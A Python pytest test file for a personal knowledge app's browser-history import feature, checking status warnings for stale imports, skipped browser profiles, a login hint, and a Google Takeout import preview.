def _history(vault, last=None, hours=6, login=False, keys=("chrome/Default",)):
    """status.history_row with a browse state imported at `last` (None: never imported)."""
    f = vault / ".keepfold" / "browse" / "state.json"
    f.parent.mkdir(parents=True, exist_ok=True)
    f.write_text(
        json.dumps({"sources": dict.fromkeys(keys, {}), **({"last_run": last} if last else {})}),
        encoding="utf-8",
    )
    b = {
        "available": True,
        "settings": {"auto_import_hours": hours},
        "login": {"supported": True, "exists": login},
    }
    return status.history_row(vault, b, now=datetime(2026, 11, 19, 12, tzinfo=UTC))


def _found(monkeypatch, home, *keys):
    from keepfold.browse import sources

    monkeypatch.setattr(
        sources,
        "discover",
        lambda *a, **k: [sources.Source(*key.split("/"), home / key) for key in keys],
    )


def test_status_browsing_history_row(vault, home, monkeypatch):
    """Status warns when history imports stopped (twice auto_import_hours without one), only
    after a first import; auto import off says so; the login hint shows while login is off."""
    _found(monkeypatch, home, "chrome/Default", "comet/Default")
    never = _history(vault)
    assert never["state"] == "off" and never["value"] == "never imported"
    assert "import" not in never and "login_hint" not in never and "at" not in never
    fresh = _history(vault, "2026-11-19T03:00:00Z")  # 9 h ago, under 2 x 6 h
    assert fresh["state"] == "ok" and fresh["at"] == "2026-11-19T03:00:00Z"
    assert fresh["value"] == "last import {ago}" and "import" not in fresh
    assert fresh["login_hint"] is True and fresh["action"]["go"] == "browse"
    stale = _history(vault, "2026-11-17T09:00:00Z")
    assert stale["state"] == "warn" and stale["import"] == ["chrome/Default"]
    assert stale["detail"] == "Last import {ago}: newer visits are not in Keepfold yet."
    assert _history(vault, "2026-11-17T09:00:00Z", login=True)["login_hint"] is False
    off = _history(vault, "2026-11-01T00:00:00Z", hours=0)
    assert off["state"] == "off" and "Automatic import is off" in off["detail"]
    assert off["action"] == {"go": "browse", "label": "Open"} and "import" not in off
    assert "login_hint" not in off
    # no vault, or a broken state: never imported, no error
    assert status.history_row(None, {"available": True})["value"] == "never imported"
    assert _history(vault, "not a time")["value"] == "never imported"


def test_status_import_button_leaves_unticked_profiles_out(vault, home, monkeypatch):
    """Status's Import new history now posts the automatic import's sources: imported before,
    still on this computer, never one unticked (browse.skip_profiles)."""
    _found(monkeypatch, home, "chrome/Default", "comet/Default", "edge/Default")
    cfg = home / ".keepfold" / "config.yaml"
    cfg.parent.mkdir(exist_ok=True)
    cfg.write_text("browse:\n  skip_profiles: [comet/Default]\n", encoding="utf-8")
    keys = ("chrome/Default", "comet/Default", "gone/Default")
    stale = _history(vault, "2026-11-17T09:00:00Z", keys=keys)
    assert stale["state"] == "warn" and stale["import"] == ["chrome/Default"]


def test_status_history_row_through_the_app(app, vault, home, monkeypatch):
    """The /api/status row reads the vault's browse state, and the Run key for the hint."""
    _found(monkeypatch, home, "edge/Default")
    monkeypatch.setattr(status, "login_file", lambda: None)  # the Run key, as on Windows
    f = vault / ".keepfold" / "browse" / "state.json"
    f.parent.mkdir(parents=True, exist_ok=True)
    f.write_text(
        json.dumps({"last_run": "2026-01-01T00:00:00Z", "sources": {"edge/Default": {}}}),
        encoding="utf-8",
    )
    r = next(r for r in call(app, "GET", "/api/status")[1]["rows"] if r["id"] == "history")
    assert r["state"] == "warn" and r["import"] == ["edge/Default"] and r["login_hint"] is True
    status.run_set("x")
    r = next(r for r in call(app, "GET", "/api/status")[1]["rows"] if r["id"] == "history")
    assert r["login_hint"] is False


def test_google_activity_html_says_how_many_rows_were_skipped(app, monkeypatch):
    from keepfold.browse import sources, takeout

    monkeypatch.setattr(sources, "discover", lambda *a, **k: [])
    path = EXPORTS / "takeout_html" / "Takeout" / "My Activity" / "Search" / "MyActivity.html"
    call(app, "POST", "/api/import/preview", {"source": "google-activity", "path": str(path)})
    line = wait_job(app)["result"]["lines"][0]
    assert line.endswith("Search 1. 1 row skipped (unreadable date).")
    monkeypatch.setattr(takeout, "records", lambda p: takeout.Rows())
    call(app, "POST", "/api/import/preview", {"source": "google-activity", "path": str(path)})
    err = wait_job(app)["error"]
    assert "some languages are not read yet" in err and "JSON" not in err
